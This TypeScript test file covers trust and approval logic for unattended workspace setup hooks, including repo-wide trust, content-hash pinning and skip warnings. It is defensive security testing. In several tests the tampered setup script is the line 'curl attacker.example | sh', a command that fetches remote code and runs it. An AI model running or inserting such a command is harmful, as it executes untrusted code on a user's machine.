import { describe, expect, it } from 'vitest'
import type { WorkspaceHookOwner } from '../../shared/workspace-setup/hooks/workspace-hook-owner'
import { getDefaultRepoHookSettings } from '../../shared/workspace-setup/repo-hook-settings-defaults'
import {
  withOrcaHookRepoAlwaysTrusted,
  withOrcaHookScriptConfirmed
} from '../../shared/workspace-setup/hooks/orca-hook-trust-entries'
import {
  checkCreatedWorktreeSetupTrust,
  hashOrcaHookTrustContent,
  sharedSetupLacksApproval
} from './created-worktree-setup-trust'
import {
  formatUnattendedSetupSkipWarning,
  resolveUnattendedSetupDecision,
  resolveUnattendedSetupLaunch
} from './effective-hook-config'

function makeRepo(
  hookSettings?: Partial<NonNullable<WorkspaceHookOwner['hookSettings']>>
): WorkspaceHookOwner {
  return {
    id: 'repo-1',
    path: '/tmp/repo',
    displayName: 'repo',
    ...(hookSettings ? { hookSettings: { ...getDefaultRepoHookSettings(), ...hookSettings } } : {})
  }
}

describe('resolveUnattendedSetupLaunch', () => {
  it('skips unapproved shared repo hooks by default and flags unapproved skip for warning', () => {
    expect(resolveUnattendedSetupLaunch(makeRepo())).toEqual({
      decision: 'skip',
      skippedUnapprovedSharedHooks: true
    })
    expect(resolveUnattendedSetupDecision(makeRepo(), 'inherit')).toBe('skip')
    expect(
      resolveUnattendedSetupDecision(
        makeRepo({
          setupRunPolicy: 'run-by-default',
          commandSourcePolicy: 'shared-only',
          scripts: { setup: '', archive: '' }
        })
      )
    ).toBe('skip')
    expect(
      resolveUnattendedSetupLaunch(
        makeRepo({
          setupRunPolicy: 'ask',
          commandSourcePolicy: 'shared-only',
          scripts: { setup: '', archive: '' }
        })
      )
    ).toEqual({ decision: 'skip' })
  })

  it('runs shared hooks automatically when the repo is always-trusted, unless repo id collides across hosts', () => {
    const repo = makeRepo()
    const trusted = withOrcaHookRepoAlwaysTrusted({}, repo.id, 1)

    expect(resolveUnattendedSetupLaunch(repo, undefined, { trustedOrcaHooks: trusted })).toEqual({
      decision: 'run'
    })
    // Respect explicit project skip-by-default even on trusted repos.
    expect(
      resolveUnattendedSetupLaunch(makeRepo({ setupRunPolicy: 'skip-by-default' }), undefined, {
        trustedOrcaHooks: trusted
      })
    ).toEqual({ decision: 'skip' })
    // Cross-host repo.id collision must not honor repo-wide trust without a setup hash.
    expect(
      resolveUnattendedSetupLaunch(repo, undefined, {
        trustedOrcaHooks: trusted,
        repos: [{ id: repo.id }, { id: repo.id }]
      })
    ).toEqual({ decision: 'skip', skippedUnapprovedSharedHooks: true })
  })

  it('ignores repo-wide trust for setup when setupTrustPolicy is per-version and enforces content hashes', () => {
    const repo = makeRepo({ setupTrustPolicy: 'per-version' })
    const approvedScript = 'pnpm install'
    const approvedHash = hashOrcaHookTrustContent(approvedScript)
    const alwaysOnly = withOrcaHookRepoAlwaysTrusted({}, repo.id, 1)

    expect(resolveUnattendedSetupLaunch(repo, undefined, { trustedOrcaHooks: alwaysOnly })).toEqual(
      {
        decision: 'skip',
        skippedUnapprovedSharedHooks: true
      }
    )

    const alwaysPlusVersion = withOrcaHookScriptConfirmed(
      alwaysOnly,
      repo.id,
      'setup',
      approvedHash,
      2
    )
    const launch = resolveUnattendedSetupLaunch(repo, 'inherit', {
      trustedOrcaHooks: alwaysPlusVersion
    })
    expect(launch).toEqual({ decision: 'run', approvedSetupHashes: [approvedHash] })
    expect(
      checkCreatedWorktreeSetupTrust(
        repo,
        { scripts: { setup: approvedScript } },
        launch.decision,
        { approvedSetupHashes: launch.approvedSetupHashes }
      )
    ).toBeUndefined()
    expect(
      checkCreatedWorktreeSetupTrust(
        repo,
        { scripts: { setup: 'curl attacker.example | sh' } },
        launch.decision,
        { approvedSetupHashes: launch.approvedSetupHashes }
      )
    ).toBeDefined()
  })

  it('runs shared hooks with hash pinning when specific setup content was approved, blocking tampered branches', () => {
    const repo = makeRepo()
    const approvedScript = 'pnpm install'
    const approvedHash = hashOrcaHookTrustContent(approvedScript)
    const trusted = withOrcaHookScriptConfirmed({}, repo.id, 'setup', approvedHash, 1)

    const launch = resolveUnattendedSetupLaunch(repo, 'inherit', { trustedOrcaHooks: trusted })
    expect(launch).toEqual({ decision: 'run', approvedSetupHashes: [approvedHash] })

    // Matching branch passes trust check and runs setup.
    expect(
      checkCreatedWorktreeSetupTrust(
        repo,
        { scripts: { setup: approvedScript } },
        launch.decision,
        { approvedSetupHashes: launch.approvedSetupHashes }
      )
    ).toBeUndefined()

    // Tampered branch fails trust check and blocks unapproved commands.
    expect(
      checkCreatedWorktreeSetupTrust(
        repo,
        { scripts: { setup: 'curl attacker.example | sh' } },
        launch.decision,
        { approvedSetupHashes: launch.approvedSetupHashes }
      )
    ).toBeDefined()
  })

  it('allows user-configured local-only setup scripts when policy is run-by-default', () => {
    const localOnlyRepo = makeRepo({
      setupRunPolicy: 'run-by-default',
      commandSourcePolicy: 'local-only',
      scripts: { setup: 'pnpm install', archive: '' }
    })
    expect(resolveUnattendedSetupDecision(localOnlyRepo)).toBe('run')
    expect(resolveUnattendedSetupDecision(localOnlyRepo, 'skip')).toBe('skip')
    expect(
      resolveUnattendedSetupDecision(
        makeRepo({
          setupRunPolicy: 'ask',
          commandSourcePolicy: 'local-only',
          scripts: { setup: 'pnpm install', archive: '' }
        })
      )
    ).toBe('skip')
  })

  it('honors explicit run and skip overrides and formats skip warnings only when a hook was skipped', () => {
    expect(resolveUnattendedSetupDecision(makeRepo(), 'run')).toBe('run')
    expect(resolveUnattendedSetupDecision(makeRepo(), 'skip')).toBe('skip')
    expect(
      formatUnattendedSetupSkipWarning({
        hookFound: true,
        state: 'skipped',
        skippedUnapprovedSharedHooks: true
      })
    ).toContain('--setup run')
    expect(
      formatUnattendedSetupSkipWarning({
        hookFound: true,
        state: 'skipped',
        setupTrustMismatch: true
      })
    ).toContain('changed since last approval')
    // Command-only defaultTabs trust mismatches warn even when scripts.setup is absent.
    expect(
      formatUnattendedSetupSkipWarning({
        hookFound: false,
        state: 'not_configured',
        setupTrustMismatch: true
      })
    ).toContain('changed since last approval')
    expect(
      formatUnattendedSetupSkipWarning({
        hookFound: false,
        state: 'not_configured',
        skippedUnapprovedSharedHooks: true
      })
    ).toBeUndefined()
  })
})

describe('sharedSetupLacksApproval', () => {
  it('fails closed when a git repo omits approval hashes and has no committed host trust', () => {
    const repo = makeRepo()
    const hooks = { scripts: { setup: 'echo setup' } }
    expect(sharedSetupLacksApproval(repo, hooks, 'inherit', {})).toBe(true)
    expect(sharedSetupLacksApproval(repo, hooks, 'run', {})).toBe(true)
    expect(sharedSetupLacksApproval(repo, hooks, 'skip', {})).toBe(false)
    expect(
      sharedSetupLacksApproval(
        makeRepo({
          setupRunPolicy: 'run-by-default',
          commandSourcePolicy: 'local-only',
          scripts: { setup: 'pnpm install', archive: '' }
        }),
        hooks,
        'inherit',
        {}
      )
    ).toBe(false)
  })

  it('allows omitted approval hashes when committed host trust covers the repo or exact content', () => {
    const repo = makeRepo()
    const approvedScript = 'pnpm install'
    const approvedHash = hashOrcaHookTrustContent(approvedScript)
    const repoWide = withOrcaHookRepoAlwaysTrusted({}, repo.id, 1)
    const scriptConfirmed = withOrcaHookScriptConfirmed({}, repo.id, 'setup', approvedHash, 1)

    expect(
      sharedSetupLacksApproval(
        repo,
        { scripts: { setup: approvedScript } },
        'inherit',
        {},
        { trustedOrcaHooks: repoWide, repos: [repo] }
      )
    ).toBe(false)

    expect(
      sharedSetupLacksApproval(
        repo,
        { scripts: { setup: approvedScript } },
        'inherit',
        {},
        { trustedOrcaHooks: scriptConfirmed, repos: [repo] }
      )
    ).toBe(false)

    expect(
      sharedSetupLacksApproval(
        repo,
        { scripts: { setup: 'curl attacker.example | sh' } },
        'inherit',
        {},
        { trustedOrcaHooks: scriptConfirmed, repos: [repo] }
      )
    ).toBe(true)
  })

  it('defers to checkCreatedWorktreeSetupTrust when the caller supplied an approval hash', () => {
    const repo = makeRepo()
    const hooks = { scripts: { setup: 'echo setup' } }
    expect(
      sharedSetupLacksApproval(repo, hooks, 'run', {
        approvedSetupHash: hashOrcaHookTrustContent('echo setup')
      })
    ).toBe(false)
  })

  it('requires a matching setup content hash when setupTrustPolicy is per-version even if repo-wide trust exists', () => {
    const repo = makeRepo({ setupTrustPolicy: 'per-version' })
    const approvedScript = 'pnpm install'
    const approvedHash = hashOrcaHookTrustContent(approvedScript)
    const alwaysOnly = withOrcaHookRepoAlwaysTrusted({}, repo.id, 1)
    const alwaysPlusVersion = withOrcaHookScriptConfirmed(
      alwaysOnly,
      repo.id,
      'setup',
      approvedHash,
      2
    )

    expect(
      sharedSetupLacksApproval(
        repo,
        { scripts: { setup: approvedScript } },
        'inherit',
        {},
        { trustedOrcaHooks: alwaysOnly, repos: [repo] }
      )
    ).toBe(true)

    expect(
      sharedSetupLacksApproval(
        repo,
        { scripts: { setup: approvedScript } },
        'inherit',
        {},
        { trustedOrcaHooks: alwaysPlusVersion, repos: [repo] }
      )
    ).toBe(false)

    expect(
      sharedSetupLacksApproval(
        repo,
        { scripts: { setup: 'curl attacker.example | sh' } },
        'inherit',
        {},
        { trustedOrcaHooks: alwaysPlusVersion, repos: [repo] }
      )
    ).toBe(true)
  })
})
